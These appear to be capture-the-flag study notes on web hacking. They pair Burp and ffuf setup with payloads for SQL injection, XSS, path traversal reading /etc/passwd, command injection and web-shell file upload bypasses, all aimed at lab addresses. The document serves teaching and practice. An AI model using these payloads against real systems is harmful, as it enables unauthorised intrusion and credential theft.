# Web hacking

**When you reach for this:** you have a web app on a port and you need a way in, or you have a request and you need to know what to do with it.

## Order of operations

1. Get Burp in the path and browsing normally.
2. Map the app: directories, files, comments, parameters.
3. Test one input at a time in Repeater.
4. Confirm the class of bug, then decide whether to automate.
5. Write down the request, the payload and the response.

## Burp, minimum useful setup

1. Proxy, Proxy settings, add `127.0.0.1:8080`.
2. Browser proxied to the same address.
3. Visit `http://burp`, download the CA, import it. HTTPS then works.
4. Target, Scope settings, add the target host.
5. Interception off. Work from HTTP history and Repeater.

`Repeater` for one change at a time. `Intruder` for a wordlist in one position. `Decoder` for base64 and URL. `Comparer` when a payload seems to do nothing.

## Commands and payloads

### Discovery

```
ffuf -u http://10.10.10.10/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,403
```
- `-mc` keep only these codes. Add `-e .php,.bak` to append extensions.

```
whatweb -a 3 http://10.10.10.10
curl -sI http://10.10.10.10
```
Headers give the server, the framework and sometimes a version.

### SQL injection

```
'
' OR 1=1-- -
' ORDER BY 1-- -
' UNION SELECT NULL,NULL-- -
' UNION SELECT username,password FROM users-- -
```

- `'` first. An error or a changed page means your quote reached the query.
- `OR 1=1` makes the condition true for every row, which is why a login form lets you in.
- `ORDER BY n` until it errors gives you the column count.
- `UNION SELECT` needs the same column count, and the columns must render somewhere.

```
sqlmap -u "http://10.10.10.10/item.php?id=1" --batch --dbs
```
Only where automation is allowed. Understand the manual injection first.

### XSS

```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
```

- Reflected: it comes back in the same response.
- Stored: it is saved and served to someone else later.
- DOM: the page's own JavaScript writes your input into the document.

The alert is the proof. The impact is script running in another user's session.

### IDOR

```
GET /profile?id=12   ->   GET /profile?id=13
```
Change the identifier and see whose data comes back. Try it on API endpoints, invoice numbers and file names. No payload needed, which is why it is so common.

### File inclusion

```
?file=../../../../etc/passwd
?file=php://filter/convert.base64-encode/resource=index.php
```
- Traversal reads files on the server.
- The PHP filter wrapper reads source code that would otherwise execute. Decode the base64 in Burp's Decoder.

### Command injection

```
; id
| whoami
&& id
$(id)
```
`;` always runs the next command, `|` pipes, `&&` runs on success, `$()` substitutes. Output of `id` on the page means code execution.

### File upload

- Find where the file lands and whether you can request it.
- Change the extension: `.php`, `.phtml`, `.php5`.
- Change the `Content-Type` header.
- Double extension: `shell.php.jpg`.
- Prepend an image header if there is a magic byte check.

Executable upload is a web shell. Readable upload is still a way to host content.

## Reading the output

- A reflected payload that renders as text is encoded. One that renders as markup is XSS.
- A login bypass with `OR 1=1` tells you the query concatenates strings, which usually means the same input is injectable elsewhere.
- An `id` output means you should go to privilege escalation, not keep testing the app.

## Traps

- Interception on, so every page load pauses. Turn it off and use history.
- Changing five things in one request. One change, one look.
- Treating `alert(1)` as the finding instead of the proof.
- Skipping the cookie flags. No `HttpOnly` turns XSS into session theft.

## Background

A web app is a machine for taking your input and doing something with it. Every bug on this page is the same story: your input arrived where it should not, and the app treated it as an instruction. Learn to follow the input and new bug classes stop being new.

## Room notes

<!-- Room-specific: endpoint, parameter, technique, why it worked. -->
- [Add per room]
